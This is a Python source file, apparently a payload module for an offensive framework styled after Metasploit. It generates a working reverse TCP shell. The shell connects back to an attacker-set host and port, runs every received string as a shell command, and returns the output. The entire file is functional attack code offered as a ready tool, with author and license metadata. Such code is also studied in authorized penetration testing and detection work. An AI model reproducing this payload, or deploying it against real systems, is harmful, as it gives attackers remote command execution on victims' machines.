from collections.abc import Sequence

from extension.payload.python.base import PythonPayload
from libs.arch import ARCH_PYTHON
from libs.platform import PLATFORM_PYTHON
from terasploit.module.payload import SINGLE, Payload


class TerasploitModule(Payload, PythonPayload):
    """Python reverse TCP payload."""

    NAME: str = "Python Command Shell, Reverse TCP (via Python)"
    DESCRIPTION: str = "Reverse Python connect back shell"
    AUTHOR: Sequence = ["4steroth"]
    LICENSE: str = "BSD-3-CLAUSE"
    VERSION: str = "1.0"
    RANK: str = "normal"
    REFERENCES: Sequence = []
    PAYLOAD_TYPE: str = SINGLE
    HANDLER = None
    ARCH: Sequence = [ARCH_PYTHON]
    PLATFORM: Sequence = [PLATFORM_PYTHON]
    OPTIONS: Sequence = ["LHOST", "LPORT"]

    def generate(self, ctx) -> bytes | str:
        """Generate python reverse tcp payload."""
        host = ctx.get_option("LHOST")
        port = ctx.get_option("LPORT")

        payload = [
            "import socket as s",
            "import subprocess as r",
            "so=s.socket(s.AF_INET,s.SOCK_STREAM)",
            f"so.connect(('{host}',{port}))",
            "while True:",
            "    d=so.recv(1024)",
            "    if len(d)==0:",
            "        break",
            "    p=r.Popen(d.decode('utf-8'),shell=True,stdin=r.PIPE,stdout=r.PIPE,stderr=r.PIPE)",
            "    o=p.stdout.read()+p.stderr.read()",
            "    so.send(o)",
        ]

        return self.py_create_exec_stub("\n".join(payload))
